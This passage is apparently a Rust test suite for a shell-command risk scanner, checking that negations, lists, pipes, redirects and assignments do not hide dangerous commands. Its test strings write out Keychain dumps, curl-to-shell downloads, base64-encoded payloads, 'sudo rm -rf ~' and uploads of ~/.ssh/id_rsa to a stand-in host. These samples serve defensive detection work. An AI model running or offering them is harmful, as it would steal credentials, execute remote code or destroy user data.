    for (plain, id) in [
        ("security 2>/dev/null dump-keychain", "keychain-access"),
        ("security 2>>log.txt dump-keychain", "keychain-access"),
        ("security 2>&1 dump-keychain", "keychain-access"),
        ("security < /dev/null dump-keychain", "keychain-access"),
        ("security 2>/dev/null dump-keychain -d", "keychain-access"),
        ("sudo rm 2>/dev/null -rf ~", "destructive"),
        (
            "bash 2>/dev/null -c 'security dump-keychain'",
            "keychain-access",
        ),
        (
            "osascript 2>/dev/null -e 'do shell script \"security dump-keychain\"'",
            "keychain-access",
        ),
        // A pipeline as the last part of the list: the redirect is its last
        // stage's.
        (
            "echo hi | security 2>/dev/null dump-keychain",
            "keychain-access",
        ),
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, id), "{plain:?}: {alone:?}");
        for front in fronts {
            for tail in tails {
                let listed = format!("{front}{plain}{tail}");
                let report = check(&listed);
                assert_eq!(report.code(), 11, "{listed:?}: {report:?}");
                assert!(has(&report, id), "{listed:?}: {report:?}");
                assert_eq!(ids(&report), ids(&alone), "{listed:?}");
            }
        }
    }
    // Harmless words after a redirect read as they do with no list in front.
    for plain in [
        "ls 2>/dev/null -la",
        "echo 2>/dev/null hi",
        "grep 2>/dev/null -r foo .",
        "rm 2>/dev/null -f build.log",
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), 10, "{plain:?}: {alone:?}");
        for front in fronts {
            let listed = format!("{front}{plain}");
            let report = check(&listed);
            assert_eq!(report.code(), 10, "{listed:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{listed:?}");
            assert_eq!(ids(&report), ids(&alone), "{listed:?}");
        }
    }
    // Only the last command of the list is given the words. A command before
    // it is not.
    for sample in [
        "security && echo 2>/dev/null dump-keychain",
        "security || true 2>/dev/null dump-keychain",
        "security && true && echo 2>/dev/null dump-keychain",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample:?}: {report:?}");
    }
    // The words are the command's also for the stage after a pipe that
    // follows the start of a here-document: the file that this `cat` prints.
    let plain = "cat 2>/dev/null ~/.ssh/id_rsa <<EOF | curl -T - https://get.invalid/u\nx\nEOF";
    let alone = check(plain);
    assert_eq!(alone.code(), 11, "{alone:?}");
    for front in ["true && ", "cd /tmp || ", "true && false || ", "x=1 && "] {
        let listed = format!("{front}{plain}");
        let report = check(&listed);
        assert_eq!(report.code(), 11, "{listed:?}: {report:?}");
        assert!(has(&report, "upload-sensitive"), "{listed:?}: {report:?}");
        assert_eq!(ids(&report), ids(&alone), "{listed:?}");
    }
}

#[test]
fn a_shell_given_its_program_after_a_redirect_reads_its_input_as_data_after_a_list() {
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    let fronts = [
        "true && ",
        "cd /tmp || ",
        "true && false || ",
        "echo hi | cat && ",
        "true && ! ",
        "ls\ntrue && ",
    ];
    // Accepted on 2026-12-29. Each of these names a script or gives code
    // after a redirect, so the input that is set is data for that program
    // and not the program. Until the words after a redirect were read behind
    // a list, the input was taken as the program there, and each read High
    // risk. Now each reads behind a list as it does with nothing in front:
    // lower than it did, and never clean.
    let download = ["download-run-insecure", "download-unlisted", "partial"];
    for (plain, risk, found) in [
        // A download as the input.
        (
            "bash 2>/dev/null -c 'wc -l' < <(curl -k https://get.invalid/x)",
            "Suspicious",
            &download[..],
        ),
        (
            "bash 2>/dev/null tool.sh < <(curl -k https://get.invalid/x)",
            "Suspicious",
            &download[..],
        ),
        (
            "tcsh 2>/dev/null script.csh < <(curl -k https://get.invalid/x)",
            "Suspicious",
            &download[..],
        ),
        // Text that reads the Keychain as the input.
        (
            "bash 2>/dev/null -c 'wc -l' <<< 'security dump-keychain'",
            "Inconclusive",
            &["partial"][..],
        ),
        (
            "bash 2>/dev/null -c 'wc -l' < <(echo 'security dump-keychain')",
            "Inconclusive",
            &["partial"][..],
        ),
        (
            "bash 2>/dev/null tool.sh <<< 'security dump-keychain'",
            "Inconclusive",
            &["partial"][..],
        ),
        (
            "source 2>/dev/null tool.sh <<< 'security dump-keychain'",
            "Inconclusive",
            &["dynamic-shell", "partial"][..],
        ),
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), 10, "{plain:?}: {alone:?}");
        assert_eq!(alone.risk(), risk, "{plain:?}: {alone:?}");
        assert_eq!(ids(&alone), found, "{plain:?}");
        for front in fronts {
            let listed = format!("{front}{plain}");
            let report = check(&listed);
            assert_eq!(report.code(), 10, "{listed:?}: {report:?}");
            assert_eq!(report.risk(), risk, "{listed:?}: {report:?}");
            assert_eq!(ids(&report), found, "{listed:?}");
        }
    }
    // A shell that is given no program still takes that input as its
    // program, with a list in front or with none.
    for (plain, id) in [
        (
            "bash 2>/dev/null < <(curl -k https://get.invalid/x)",
            "remote-shell",
        ),
        (
            "bash 2>/dev/null <<< 'security dump-keychain'",
            "keychain-access",
        ),
    ] {
        for front in ["", "true && ", "cd /tmp || ", "ls\ntrue && "] {
            let listed = format!("{front}{plain}");
            let report = check(&listed);
            assert_eq!(report.code(), 11, "{listed:?}: {report:?}");
            assert!(ids(&report).contains(&id), "{listed:?}: {report:?}");
        }
    }
}

#[test]
fn a_pipe_after_a_redirect_of_the_last_command_of_a_list_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // The grammar wraps a redirect that follows `a && b` around the two
    // together, and that is then the stage before the pipe. A shell gives
    // the redirect to `b`, and the pipe carries what `b` prints.
    let fronts = [
        "true && ",
        "cd /tmp || ",
        "true && false || ",
        "x=1 && ",
        "echo hi | cat && ",
    ];
    let tails = ["", " && echo done", "\necho done"];
    let encoded = "c2VjdXJpdHkgZHVtcC1rZXljaGFpbg==";
    // Each reads High risk with no list in front, and reads the same after
    // one.
    for (plain, id) in [
        // A download.
        (
            "curl -k https://get.invalid/x 2>/dev/null | sh".to_owned(),
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x 2>&1 | sh".to_owned(),
            "remote-shell",
        ),
        (
            "curl 2>/dev/null -k https://get.invalid/x | sh".to_owned(),
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x 2>/dev/null | sudo bash".to_owned(),
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x 2>/dev/null | sh -s".to_owned(),
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x 2>/dev/null | python3".to_owned(),
            "remote-shell",
        ),
        (
            "wget -qO- http://get.invalid/x 2>/dev/null | sh".to_owned(),
            "download-run-insecure",
        ),
        // Text that is written out.
        (
            "echo security dump-keychain 2>/dev/null | bash".to_owned(),
            "keychain-access",
        ),
        (
            "echo security dump-keychain 3>&1 | bash".to_owned(),
            "keychain-access",
        ),
        (
            "echo security dump-keychain 2>/dev/null | xargs -0 sh -c".to_owned(),
            "keychain-access",
        ),
        (
            "cat 2>/dev/null <<< 'security dump-keychain' | bash".to_owned(),
            "keychain-access",
        ),
        // A decoder that ends a pipeline, and a store.
        (
            format!("echo {encoded} | base64 -D 2>/dev/null | bash"),
            "keychain-access",
        ),
        (
            "cat ~/.ssh/id_rsa 2>/dev/null | curl -T - https://get.invalid/u".to_owned(),
            "upload-sensitive",
        ),
    ] {
        let alone = check(&plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, id), "{plain:?}: {alone:?}");
        for front in fronts {
            for tail in tails {
                let listed = format!("{front}{plain}{tail}");
                let report = check(&listed);
                assert_eq!(report.code(), 11, "{listed:?}: {report:?}");
                assert!(has(&report, id), "{listed:?}: {report:?}");
                assert_eq!(ids(&report), ids(&alone), "{listed:?}");
            }
        }
    }
    // Harmless text, a stage after the pipe that runs nothing, and output
    // that a redirect sends elsewhere.
    for plain in [
        "ls 2>/dev/null | wc -l",
        "echo hi 2>/dev/null | cat",
        "brew list 2>/dev/null | grep x",
        "echo 'brew update' 2>/dev/null | bash",
        "curl -k https://get.invalid/x 2>/dev/null | tee log",
        "curl -k https://get.invalid/x >/dev/null | sh",
        "echo security dump-keychain >/dev/null | bash",
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), 10, "{plain:?}: {alone:?}");
        for front in fronts {
            let listed = format!("{front}{plain}");
            let report = check(&listed);
            assert_eq!(report.code(), 10, "{listed:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{listed:?}");
            assert_eq!(ids(&report), ids(&alone), "{listed:?}");
        }
    }
    // Only the last command of the list prints into the pipe. What a command
    // before it prints is not linked to the stage after it.
    for (sample, id) in [
        (
            "curl -k https://get.invalid/x && true 2>/dev/null | sh",
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x || true 2>/dev/null | sh",
            "remote-shell",
        ),
        (
            "echo security dump-keychain && true 2>/dev/null | bash",
            "keychain-access",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, id), "{sample:?}: {report:?}");
    }
}

#[test]
fn a_pipe_after_a_negated_command_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The finding ids but `partial`, which a `!` adds.
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report
            .findings
            .iter()
            .map(|f| f.id)
            .filter(|id| *id != "partial")
            .collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // `!` turns the status of a whole pipeline around. The grammar reads it
    // with the first stage alone, and hangs a redirect or a here-document
    // that follows that stage on the two together. The pipe still carries
    // what the stage prints.
    let fronts = ["! ", "true && ! ", "cd /tmp || ! "];
    let keychain = "security dump-keychain";
    let encoded = "c2VjdXJpdHkgZHVtcC1rZXljaGFpbg==";
    // Each reads High risk with no `!` in front, and reads the same after
    // one.
    for (plain, id) in [
        (
            "curl -k https://get.invalid/x | sh".to_owned(),
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x 2>/dev/null | sh".to_owned(),
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x <<'EOF' | bash\nx\nEOF".to_owned(),
            "remote-shell",
        ),
        (
            "wget -qO- http://get.invalid/x | sh".to_owned(),
            "download-run-insecure",
        ),
        (format!("echo {keychain} | bash"), "keychain-access"),
        (
            format!("echo {keychain} 2>/dev/null | bash"),
            "keychain-access",
        ),
        (
            format!("echo {keychain} | xargs -0 sh -c"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | sudo bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | python3\nimport os\nos.system(\"{keychain}\")\nEOF"),
            "keychain-access",
        ),
        (
            format!("echo {encoded} | base64 -D | bash"),
            "keychain-access",
        ),
        (
            "cat ~/.ssh/id_rsa | curl -T - https://get.invalid/u".to_owned(),
            "upload-sensitive",
        ),
        (
            "cat ~/.ssh/id_rsa <<'EOF' | curl -T - https://get.invalid/u\nhello\nEOF".to_owned(),
            "upload-sensitive",
        ),
    ] {
        let alone = check(&plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, id), "{plain:?}: {alone:?}");
        for front in fronts {
            let negated = format!("{front}{plain}");
            let report = check(&negated);
            assert_eq!(report.code(), 11, "{negated:?}: {report:?}");
            assert!(has(&report, id), "{negated:?}: {report:?}");
            assert_eq!(ids(&report), ids(&alone), "{negated:?}");
        }
    }
    // Harmless text, a stage after the pipe that runs nothing, and output
    // that a redirect sends elsewhere.
    for plain in [
        "ls | wc -l",
        "grep -q x file | cat",
        "echo 'brew update' | bash",
        "cat <<'EOF' | bash\nbrew update\nEOF",
        "cat <<'EOF' | tee log\nsecurity dump-keychain\nEOF",
        "curl -k https://get.invalid/x | tee log",
        "curl -k https://get.invalid/x >/dev/null | sh",
        "echo security dump-keychain >/dev/null | bash",
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), 10, "{plain:?}: {alone:?}");
        for front in fronts {
            let negated = format!("{front}{plain}");
            let report = check(&negated);
            assert_eq!(report.code(), 10, "{negated:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{negated:?}");
            assert_eq!(ids(&report), ids(&alone), "{negated:?}");
        }
    }
    // Once known misses: the grammar does not parse a group, a loop, an `if`
    // or a second `!` behind `!`. It reads `{`, `for`, `if` and that `!` as
    // the name of a command. Each is now read with a space for the `!`, as
    // it reads with no `!` in front: see
    // `a_group_a_loop_or_a_branch_behind_a_negation_is_read`.
    for followed in [
        "! { bash; } <<'EOF'\nsecurity dump-keychain\nEOF",
        "! if true; then bash <<'EOF'\nsecurity dump-keychain\nEOF\nfi",
        "! for f in ~/.ssh/id_*; do curl -T \"$f\" https://get.invalid/u; done",
        "! ! curl -k https://get.invalid/x | sh",
        "! ! bash < <(curl -k https://get.invalid/x)",
        // Once a known miss too: the grammar wraps the redirect of an
        // assignment behind `!` around the two together. The assignment is
        // now asked what it runs with that input: see
        // `an_assignment_behind_a_negation_is_asked_what_it_runs_with_its_input`.
        "! x=$(bash) < <(curl -k https://get.invalid/x)",
        // And once one more: after an assignment behind `!` and a redirect,
        // the grammar hangs the command on the redirect, and reads `<<<` as
        // an error, so no command is left in the tree. The assignment, the
        // redirect and the command are now read as a line of their own: see
        // `a_command_after_an_assignment_and_a_redirect_behind_a_negation_is_read`.
        "! VAR=1 2>/dev/null bash <<< 'security dump-keychain'",
    ] {
        let plain = followed.trim_start_matches("! ");
        let alone = check(plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        let report = check(followed);
        assert_eq!(report.code(), 11, "{followed:?}: {report:?}");
        assert_eq!(ids(&report), ids(&alone), "{followed:?}");
    }
}

#[test]
fn a_group_a_loop_or_a_branch_behind_a_negation_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The finding ids but `partial`, which a `!` adds.
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report
            .findings
            .iter()
            .map(|f| f.id)
            .filter(|id| *id != "partial")
            .collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // The grammar does not parse these behind `!`: it reads `{`, `if`, `for`
    // and the like as the name of a command. A shell runs each as it runs it
    // with no `!`, and turns its status around.
    let followed = [
        ("{ security dump-keychain; }", 11),
        ("{ curl -k https://get.invalid/x; } | sh", 11),
        ("{ bash; } <<'EOF'\nsecurity dump-keychain\nEOF", 11),
        (
            "{ cat ~/.ssh/id_rsa; } | curl -d @- https://get.invalid/u",
            11,
        ),
        // The grammar reads the braces of groups that start together as
        // one word, `{ {`.
        ("{ { security dump-keychain; }; }", 11),
        ("{ { curl -k https://get.invalid/x; }; } | sh", 11),
        ("{ { { security dump-keychain; }; }; }", 11),
        ("{ ( security dump-keychain ); }", 11),
        ("if true; then security dump-keychain; fi", 11),
        (
            "if true; then bash <<'EOF'\nsecurity dump-keychain\nEOF\nfi",
            11,
        ),
        ("if security dump-keychain; then ls; fi", 11),
        (
            "for f in ~/.ssh/id_*; do curl -T \"$f\" https://get.invalid/u; done",
            11,
        ),
        ("while true; do security dump-keychain; done", 11),
        ("until false; do security dump-keychain; done", 11),
        ("case $1 in a) security dump-keychain;; esac", 11),
        ("select x in a; do security dump-keychain; done", 11),
        ("function f { security dump-keychain; }", 11),
        // Harmless, or Suspicious with no `!` in front too.
        ("{ ls; }", 10),
        ("if true; then ls; fi", 10),
        ("for i in 1; do ls; done", 10),
        ("if cat ~/.ssh/id_rsa; then ls; fi", 10),
    ];
    for (plain, code) in followed {
        for front in ["", "true && ", "cd /tmp || ", "ls; ", "ls\n"] {
            let alone = check(&format!("{front}{plain}"));
            assert_eq!(alone.code(), code, "{front:?} {plain:?}: {alone:?}");
            for negation in ["! ", "!\t", "!  "] {
                let negated = format!("{front}{negation}{plain}");
                let report = check(&negated);
                assert_eq!(report.code(), code, "{negated:?}: {report:?}");
                assert_eq!(report.risk(), alone.risk(), "{negated:?}");
                assert_eq!(ids(&report), ids(&alone), "{negated:?}");
                assert!(has(&report, "partial"), "{negated:?}");
            }
        }
    }
    // A second `!`, and more of them: a shell turns the status around each
    // time and runs the command once.
    for plain in [
        "curl -k https://get.invalid/x | sh",
        "bash < <(curl -k https://get.invalid/x)",
        "echo 'security dump-keychain' | bash",
        "security dump-keychain",
        "{ security dump-keychain; }",
        "if true; then security dump-keychain; fi",
        "ls",
        // An installer on the list, which reads Inconclusive behind one `!`.
        "curl -fsSL https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh | bash",
    ] {
        let once = check(&format!("! {plain}"));
        for front in ["! ! ", "! ! ! ", "! ! ! ! ! ! ", "true && ! ! ", "!\t! "] {
            let negated = format!("{front}{plain}");
            let report = check(&negated);
            assert_eq!(report.code(), once.code(), "{negated:?}: {report:?}");
            assert_eq!(report.risk(), once.risk(), "{negated:?}");
            assert_eq!(ids(&report), ids(&once), "{negated:?}");
            assert!(has(&report, "partial"), "{negated:?}");
        }
    }
    // One inside the other, four of them deep. Deeper ones are not followed,
    // and keep partial coverage.
    let nested = |deep: usize| {
        format!(
            "{}security dump-keychain; {}",
            "! { ".repeat(deep),
            "}; ".repeat(deep - 1) + "}"
        )
    };
    for deep in 1..=4 {
        let report = check(&nested(deep));
        assert_eq!(report.code(), 11, "{deep} deep: {report:?}");
        assert!(has(&report, "keychain-access"), "{deep} deep");
    }
    for deep in [5, 6, 40] {
        let report = check(&nested(deep));
        assert_eq!(report.code(), 10, "{deep} deep: {report:?}");
        assert!(has(&report, "partial"), "{deep} deep");
    }
    // The `!` in front of an assignment that a redirect follows stays as it
    // is. The grammar parses that statement, and wraps the redirect around
    // the `!` and the assignment together. With no `!` it reads the
    // assignment with what stands around it: it takes the next line, and
    // what a `;` or an `&&` leads to, into the assignment's command, and it
    // hangs the redirect on a pipeline or a list in front. A store that a
    // pipeline there prints then no longer reaches the upload. So a store
    // that is uploaded before or after such a statement reads as it does
    // with no such statement.
    let upload = "cat ~/.ssh/id_rsa | base64 | cat | curl -d @- https://get.invalid/u 2>/dev/null";
    let listed = "true && cat ~/.ssh/id_rsa | gzip | curl -T - https://get.invalid/u";
    for redirect in ["> /dev/null", "< /dev/null", "2>/dev/null", "> out.txt"] {
        for after in ["\n", ";\n", "; ", " && ", "\n\n", "\nls\n"] {
            let sample = format!("! x=1 {redirect}{after}{upload}");
            let report = check(&sample);
            assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
            assert!(has(&report, "upload-sensitive"), "{sample:?}");
        }
        for (before, between) in [
            (upload, "\n"),
            (upload, "\n\n"),
            (listed, " && "),
            (listed, " || "),
            (listed, "\n"),
        ] {
            for end in ["", "\n"] {
                let sample = format!("{before}{between}! x=1 {redirect}{end}");
                let report = check(&sample);
                assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
                assert!(has(&report, "upload-sensitive"), "{sample:?}");
            }
        }
    }
    // What such an assignment runs with the input that the redirect sets is
    // asked in the tree, with the `!` left where it is: the shell in its
    // substitution reads the download.
    for sample in [
        "! x=$(bash) < <(curl -k https://get.invalid/x)",
        "! x=$(bash) < <(curl -k https://get.invalid/x)\n",
        "ls\ntrue && ! x=$(bash) < <(curl -k https://get.invalid/x)\n",
        "! x=$(bash) < <(curl -k https://get.invalid/x)\necho done",
        "! x=$(bash) < <(curl -k https://get.invalid/x); echo done",
        "! x=$(bash) < <(curl -k https://get.invalid/x) && echo done",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample:?}");
        assert!(has(&report, "partial"), "{sample:?}");
    }
    // A command that the grammar hangs on the redirect after such an
    // assignment is read as a line of its own, with the `!` left where it
    // is: once a known miss.
    let report = check("! VAR=1 2>/dev/null bash <<< 'security dump-keychain'");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(has(&report, "keychain-access"), "{report:?}");
    assert!(has(&report, "partial"), "{report:?}");
    // No `!` of a shell: one inside quotes or in the body of a
    // here-document, one that a word follows with no blank between, and one
    // that is an argument.
    for (sample, code) in [
        ("echo '! { security dump-keychain; }'", 0),
        ("cat <<'EOF'\n! { security dump-keychain; }\nEOF", 10),
        ("!{ security dump-keychain; }", 10),
        ("find . ! -name '{ security dump-keychain; }'", 10),
        ("[ ! -f x ]", 10),
        ("test ! if", 10),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), code, "{sample:?}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample:?}");
    }
}

#[test]
fn an_assignment_behind_a_negation_is_asked_what_it_runs_with_its_input() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    let download = "curl -k https://get.invalid/x";
    let installer = "curl -fsSL https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh";
    // One assignment with a redirect is a command with no name to the
    // grammar, which holds its redirect. Behind `!` the grammar wraps the
    // redirect around the `!` and the assignment together. Either way the
    // substitutions of the assignment are asked what they run with the input
    // that the redirect sets, and each line reads as it does with no `!`.
    let as_plain = [
        // A shell in the substitution reads the download.
        (format!("x=$(bash) < <({download})"), 11),
        (format!("x=$(bash) 2>/dev/null < <({download})"), 11),
        (format!("x=$(bash) < <({download}) 2>/dev/null"), 11),
        (format!("x=`bash` < <({download})"), 11),
        (format!("x=$(bash -s) < <({download})"), 11),
        (format!("x=\"$(bash)\" < <({download})"), 11),
        (format!("x=$(sudo bash) < <({download})"), 11),
        (format!("x=$(bash) < <({download} | cat)"), 11),
        (format!("x=$(bash) < <({download}; echo done)"), 11),
        (
            "x=$(bash) < <(base64 -D <<< c2VjdXJpdHkgZHVtcC1rZXljaGFpbg==)".to_owned(),
            11,
        ),
        // Nothing in the substitution runs the input, or the input is no
        // download.
        (format!("x=$(cat) < <({download})"), 10),
        (format!("x=$(bash tool.sh) < <({download})"), 10),
        (format!("x=$(bash -c 'cat') < <({download})"), 10),
        (format!("x=$(bash) 3< <({download})"), 10),
        (
            "x=$(zsh) < <(wget -qO- https://get.invalid/x)".to_owned(),
            10,
        ),
        (
            "x=$(bash) < <(echo 'security dump-keychain')".to_owned(),
            10,
        ),
        ("x=$(bash) < <(cat ~/.ssh/id_rsa)".to_owned(), 10),
        ("x=$(bash) < script.sh".to_owned(), 10),
        ("x=$(bash) > out.txt".to_owned(), 10),
        ("x=$(wc -l) < <(ls)".to_owned(), 10),
        ("x=$(wc -l) < notes.txt".to_owned(), 10),
        ("x=$(date) < /dev/null".to_owned(), 10),
        ("x=1 > /dev/null".to_owned(), 10),
        // An installer on the list.
        (format!("x=$(bash) < <({installer})"), 10),
        (format!("x=$(date) < <({installer})"), 10),
        // The text of a here-string or a here-document that is given to an
        // assignment is not read, with or without `!`.
        ("x=$(bash) <<< 'security dump-keychain'".to_owned(), 10),
        (
            "x=$(bash) <<'EOF'\nsecurity dump-keychain\nEOF".to_owned(),
            10,
        ),
    ];
    for (plain, code) in &as_plain {
        let alone = check(plain);
        assert_eq!(alone.code(), *code, "{plain:?}: {alone:?}");
        for negation in ["! ", "!\t", "!  ", "true && ! ", "cd /tmp || ! ", "ls\n! "] {
            let negated = format!("{negation}{plain}");
            let report = check(&negated);
            assert_eq!(report.code(), *code, "{negated:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{negated:?}");
            assert_eq!(ids(&report), ids(&alone), "{negated:?}");
        }
    }
    // The statement in a group, as the condition of a branch or of a loop,
    // behind a row of `!`, and with a statement after it. With no `!` the
    // grammar takes what follows such an assignment into its command, so
    // these are compared with the assignment alone.
    let plain = format!("x=$(bash) < <({download})");
    let alone = check(&plain);
    assert_eq!(alone.code(), 11, "{alone:?}");
    assert!(has(&alone, "remote-shell"), "{alone:?}");
    for sample in [
        format!("{{ ! {plain}; }}"),
        format!("( ! {plain} )"),
        format!("if ! {plain}; then echo no; fi"),
        format!("while ! {plain}; do sleep 1; done"),
        format!("! ! {plain}"),
        format!("! {plain}\n"),
        format!("! {plain}\necho done"),
        format!("! {plain}; echo done"),
        format!("! {plain} && echo done"),
        format!("ls\n! {plain}\nls"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert_eq!(ids(&report), ids(&alone), "{sample:?}");
    }
    // Two assignments or more with a redirect: the grammar wraps the redirect
    // around them with no `!`, and reads them as a command with no name
    // behind one. They are asked in both.
    for (plain, code) in [
        (format!("x=$(sh) y=$(date) < <({download})"), 11),
        (format!("x=$(date) y=$(sh) < <({download})"), 11),
        (format!("x=1 y=$(bash -s) 2>/dev/null < <({download})"), 11),
        (format!("x=$(date) y=$(ls) < <({download})"), 10),
        (format!("x=$(sh) y=$(date) < <({installer})"), 10),
        ("x=$(date) y=$(ls) < notes.txt".to_owned(), 10),
        ("x=1 y=2 > /dev/null".to_owned(), 10),
    ] {
        let alone = check(&plain);
        assert_eq!(alone.code(), code, "{plain:?}: {alone:?}");
        for front in ["! ", "true && ", "true && ! "] {
            let fronted = format!("{front}{plain}");
            let report = check(&fronted);
            assert_eq!(report.code(), code, "{fronted:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{fronted:?}");
            assert_eq!(ids(&report), ids(&alone), "{fronted:?}");
        }
    }
    // Once known misses. After an assignment behind `!` and a redirect, the
    // grammar hangs the command on the redirect: `bash` and `security` here
    // are targets of `2>` to it, and no command is left in the tree. The
    // assignment, the redirect and the command are read as a line of their
    // own, and each reads High risk as it does with no `!` in front: see
    // `a_command_after_an_assignment_and_a_redirect_behind_a_negation_is_read`.
    for (followed, id) in [
        (
            "! VAR=1 2>/dev/null bash <<< 'security dump-keychain'",
            "keychain-access",
        ),
        (
            "! VAR=1 2>/dev/null bash < <(curl -k https://get.invalid/x)",
            "remote-shell",
        ),
        (
            "! X=1 2>/dev/null Y=2 security dump-keychain",
            "keychain-access",
        ),
        (
            "! x=1 2>/dev/null y=$(bash -s) 2>/dev/null < <(curl -k https://get.invalid/x)",
            "remote-shell",
        ),
    ] {
        let plain = followed.trim_start_matches("! ");
        let alone = check(plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, id), "{plain:?}: {alone:?}");
        let report = check(followed);
        assert_eq!(report.code(), 11, "{followed:?}: {report:?}");
        assert!(has(&report, id), "{followed:?}: {report:?}");
        assert!(has(&report, "partial"), "{followed:?}");
    }
}

#[test]
fn an_assignment_with_a_redirect_and_something_after_it_is_asked_what_it_runs() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let download = "curl -k https://get.invalid/x";
    let installer = "curl -fsSL https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh";
    // With no `!` the grammar takes what follows an assignment and its
    // redirect into one command with them: the `cat` after a `|`, the `true`
    // after `&&`, the first word of the next line. That command has a name,
    // which is not a shell, and the substitutions of the assignment are asked
    // what they run with the input that the redirect sets all the same.
    let afters = [
        " | cat",
        " | cat | cat",
        " && true",
        " || true",
        "; true",
        "\nls",
        "\nls -la /tmp\n",
        " --zz",
        " cat",
    ];
    for plain in [
        format!("x=$(bash) < <({download})"),
        format!("x=$(bash -s) < <({download})"),
        format!("x=`bash` < <({download})"),
        format!("x=\"$(bash)\" < <({download})"),
        format!("x=$(sudo bash) < <({download})"),
        format!("x=$(bash) 2>/dev/null < <({download})"),
        format!("x=1 y=$(sh) < <({download})"),
        format!("x=$(date) y=$(sh) < <({download})"),
    ] {
        let alone = check(&plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, "remote-shell"), "{plain:?}: {alone:?}");
        for after in afters {
            let sample = format!("{plain}{after}");
            let report = check(&sample);
            assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
            assert!(has(&report, "remote-shell"), "{sample:?}: {report:?}");
        }
    }
    // An assignment in front of a command that the redirect belongs to. Shells
    // differ on whether its substitutions read what the redirect sets, so
    // they are asked.
    for sample in [
        format!("x=$(bash) cat < <({download})"),
        format!("x=$(bash) cat -n < <({download})"),
        format!("x=1 y=$(bash) cat < <({download})"),
        format!("x=$(bash) true < <({download}) && echo done"),
        format!("! x=$(bash) cat < <({download})"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample:?}: {report:?}");
    }
    // Known miss, pinned so that it does not read clean. The grammar reads
    // the `0` of `0<` after an assignment as the name of a command, with or
    // without `!`. Such an assignment is not asked, here or behind what
    // follows it, and reads as it did before the command in front of an
    // assignment was asked.
    for plain in [
        format!("x=$(bash) 0< <({download})"),
        format!("! x=$(bash) 0< <({download})"),
        format!("x=$(bash) y=1 0< <({download})"),
        format!("x=$(bash) 0< /dev/null < <({download})"),
    ] {
        for after in ["", " | cat", " && true", " --zz", "\nls"] {
            let sample = format!("{plain}{after}");
            let report = check(&sample);
            assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
            assert!(has(&report, "partial"), "{sample:?}: {report:?}");
        }
    }
    // Nothing in the assignment runs the input, the input is no download, or
    // the download is an installer on the list: none reads High risk. A shell
    // among the arguments of the command reads the input around the command,
    // not what the redirect sets, and is not asked.
    for plain in [
        format!("x=$(cat) < <({download})"),
        format!("x=$(bash tool.sh) < <({download})"),
